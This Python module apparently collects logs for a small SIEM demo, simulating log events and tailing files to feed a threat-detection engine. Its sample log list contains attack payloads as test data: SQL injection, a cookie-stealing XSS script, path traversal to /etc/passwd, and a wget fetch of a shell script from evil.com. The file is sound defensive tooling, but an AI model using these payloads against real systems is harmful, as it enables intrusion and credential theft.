import os
import time
import random
import threading
from datetime import datetime
from threat_engine import analyze_log

#  Simulated log templates

SAMPLE_LOGS = [
    # Brute force
    "sshd[1234]: Failed password for root from {ip} port 22 ssh2",
    "sshd[1234]: Failed password for admin from {ip} port 22 ssh2",
    "sshd[1234]: Failed password for ubuntu from {ip} port 22 ssh2",
    "sshd[1234]: Failed password for root from {ip} port 22 ssh2",
    "sshd[1234]: Failed password for root from {ip} port 22 ssh2",
    # Web attacks
    "Apache: {ip} - - GET /index.php?id=' OR '1'='1-- HTTP/1.1 200",
    "Nginx: {ip} - - GET /search?q=<script>alert(document.cookie)</script> HTTP/1.1 200",
    "Apache: {ip} - - GET /../../../../etc/passwd HTTP/1.1 200",
    "Apache: {ip} - - GET /?cmd=wget+http://evil.com/shell.sh HTTP/1.1 200",
    # System events
    "sudo: john : incorrect password attempt ; TTY=pts/0 ; PWD=/home/john",
    "kernel: Firewall: SYN Flood detected from {ip} — dropping packets",
    "sshd: Invalid user hacker from {ip} port 49823",
    "sshd: Did not receive identification string from {ip}",
    # Normal logs (no threat)
    "sshd[5678]: Accepted password for deploy from {ip} port 22 ssh2",
    "systemd[1]: Started nginx.service — A high performance web server.",
    "cron[999]: (root) CMD (/usr/lib/apt/apt.systemd.daily)",
    "kernel: eth0: renamed from veth3ac2f1",
    "apache2: 127.0.0.1 - - GET /healthcheck HTTP/1.1 200",
]

SAMPLE_IPS = [
    "192.168.1.100", "10.0.0.55", "172.16.0.23",
    "203.0.113.42", "198.51.100.7", "45.33.32.156",
    "91.108.4.1", "185.220.101.5"
]

LOG_FILE = os.path.join(os.path.dirname(__file__), "logs", "siem.log")

# Shared in-memory log store (max 500 entries)
_log_store = []
_threat_store = []
_lock = threading.Lock()
_callbacks = []

def register_callback(fn):
    """Register a function to be called when a new threat is detected."""
    _callbacks.append(fn)

def _emit(event_type, data):
    for cb in _callbacks:
        try:
            cb(event_type, data)
        except Exception:
            pass

def get_logs(limit=100):
    with _lock:
        return list(reversed(_log_store[-limit:]))

def get_threats(limit=100):
    with _lock:
        return list(reversed(_threat_store[-limit:]))

def get_stats():
    with _lock:
        total = len(_threat_store)
        by_severity = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0}
        by_type = {}
        ips = {}
        for t in _threat_store:
            sev = t.get("severity", "LOW")
            by_severity[sev] = by_severity.get(sev, 0) + 1
            name = t.get("name", "Unknown")
            by_type[name] = by_type.get(name, 0) + 1
            ip = t.get("source_ip", "unknown")
            ips[ip] = ips.get(ip, 0) + 1

        top_threats = sorted(by_type.items(), key=lambda x: x[1], reverse=True)[:5]
        top_ips = sorted(ips.items(), key=lambda x: x[1], reverse=True)[:5]

        return {
            "total_threats": total,
            "total_logs": len(_log_store),
            "by_severity": by_severity,
            "top_threats": top_threats,
            "top_ips": top_ips,
        }

def _store_log(line, source):
    entry = {
        "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "source": source,
        "message": line.strip(),
    }
    with _lock:
        _log_store.append(entry)
        if len(_log_store) > 500:
            _log_store.pop(0)

    # Write to file
    try:
        os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
        with open(LOG_FILE, "a") as f:
            f.write(f"[{entry['timestamp']}] [{source}] {line.strip()}\n")
    except Exception:
        pass

    return entry

def _store_threat(threat):
    with _lock:
        _threat_store.append(threat)
        if len(_threat_store) > 500:
            _threat_store.pop(0)
    _emit("threat", threat)

def ingest_log(line, source="manual"):
    """Process a single log line — store it and check for threats."""
    entry = _store_log(line, source)
    threats = analyze_log(line, source)
    for t in threats:
        _store_threat(t)
    return entry, threats

def _simulate_logs():
    """Background thread that generates realistic log events continuously."""
    while True:
        try:
            template = random.choice(SAMPLE_LOGS)
            ip = random.choice(SAMPLE_IPS)
            line = template.replace("{ip}", ip)
            source = "simulated"
            ingest_log(line, source)
            # Random delay 1-4 seconds between events
            time.sleep(random.uniform(1, 4))
        except Exception:
            time.sleep(2)

def _watch_log_file(filepath, source="file"):
    """Tail a real log file if it exists."""
    if not os.path.exists(filepath):
        return
    with open(filepath, "r") as f:
        f.seek(0, 2)  # Go to end
        while True:
            line = f.readline()
            if line:
                ingest_log(line, source)
            else:
                time.sleep(0.5)

def start_collector(simulate=True, watch_file=None):
    """Start log collection in background threads."""
    if simulate:
        t = threading.Thread(target=_simulate_logs, daemon=True)
        t.start()

    if watch_file and os.path.exists(watch_file):
        t2 = threading.Thread(target=_watch_log_file, args=(watch_file,), daemon=True)
        t2.start()
